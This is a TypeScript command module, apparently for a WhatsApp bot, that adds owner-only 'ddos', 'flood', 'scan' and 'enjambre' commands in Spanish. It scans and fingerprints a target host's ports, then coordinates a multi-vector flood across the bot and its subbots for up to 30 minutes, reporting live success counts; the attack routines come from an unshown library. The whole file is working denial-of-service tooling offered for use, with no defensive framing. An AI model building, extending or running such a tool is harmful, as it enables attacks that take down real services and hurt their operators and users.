}import { reconocer, atacar, normalizar, escanear, huella, type Vector, type Stat } from '../lib/ddos-core.ts';
import { getActiveBots } from '../lib/subbot.ts';

export const command = ['ddos', 'flood', 'scan', 'enjambre'];
export const category = 'tools';
export const description = 'Recon y ataque multi-vector repartido entre el bot y todos los subbots.';
export const owner = true;
export const needsGroupMetadata = false;

const dormir = (ms: number) => new Promise((r) => setTimeout(r, ms));
const stop = { v: false };

export default async function (sock: any, msg: any, extra: any) {
    const arg = String(extra.args[0] || '');

    if (arg === 'stop' || arg === 'parar') { stop.v = true; return msg.reply('🛑 parando'); }

    if (!arg) {
        return msg.reply('*🌊 ddos*\n\n`.ddos <url> [conns] [seg]`\n`.scan <host>`\n`.ddos stop`');
    }

    const host = arg.replace(/^https?:\/\//, '').split('/')[0];
    if (!host) return msg.reply('❌ URL inválida');

    if (extra.command === 'scan') {
        const panel = await sock.sendMessage(msg.from, { text: `🔍 ${host}…` }, { quoted: msg });
        const abiertos = await escanear(host);
        if (!abiertos.length) return sock.sendMessage(msg.from, { text: 'sin puertos abiertos', edit: panel.key }).catch(() => {});
        const hs = await Promise.all(abiertos.map((p) => huella(host, p)));
        return sock.sendMessage(msg.from, {
            text: hs.map((h) => `• \`${h.puerto}\` ${h.server || '?'} ${h.title}`).join('\n'),
            edit: panel.key,
        }).catch(() => {});
    }

    const conns = Math.min(Number(extra.args[1]) || 240, 600);
    const seg = Math.min(Number(extra.args[2]) || 300, 1800);

    const panel = await sock.sendMessage(msg.from, { text: `🔍 reconociendo ${host}…` }, { quoted: msg });
    const { vectores, informe } = await reconocer(host);
    if (!vectores.length) {
        return sock.sendMessage(msg.from, { text: `❌ sin vectores\n\n${informe.join('\n')}`, edit: panel.key }).catch(() => {});
    }

    const subs = getActiveBots();
    const sockets = [sock, ...subs.values()];
    const reparto = Math.max(5, Math.floor(conns / sockets.length));
    const stats = new Map<string, Stat>(vectores.map((v) => [v.id, { total: 0, ok: 0, mal: 0, err: 0 }]));

    stop.v = false;
    await sock.sendMessage(msg.from, {
        text: `🚀 *enjambre* · ${sockets.length} sockets · ${reparto} c/u · ${seg}s\n` +
            `${informe.join('\n')}\n\n` + vectores.slice(0, 6).map((v) => `• ${v.nota}`).join('\n'),
        edit: panel.key,
    }).catch(() => {});

    const fin = Date.now() + seg * 1000;
    const tareas = sockets.map((_, i) => atacar(vectores[i % vectores.length], reparto, seg * 1000,
        stats.get(vectores[i % vectores.length].id)!, stop).catch(() => {}));

    let tic = 0;
    while (Date.now() < fin && !stop.v) {
        await dormir(4000);
        tic++;
        const filas = vectores.map((v) => {
            const st = stats.get(v.id)!;
            const muerto = st.total > 200 && st.ok / st.total < 0.05 && st.mal / st.total > 0.9;
            return `${muerto ? '⛔' : '•'} ${v.nota.slice(0, 34)} → ${st.ok}✅ ${st.mal}⚠️ ${st.err}❌`;
        });
        await sock.sendMessage(msg.from, { text: `🚀 ${tic * 4}s\n${filas.join('\n')}`, edit: panel.key }).catch(() => {});
    }

    await Promise.all(tareas);
    const resumen = vectores.map((v) => {
        const st = stats.get(v.id)!;
        return `${v.nota} → ${st.total} pet · ${st.ok} ok · ${st.mal} 4xx · ${st.err} err`;
    }).join('\n');
    await sock.sendMessage(msg.from, { text: `🏁 *fin*\n\n${resumen}`, edit: panel.key }).catch(() => {});
}
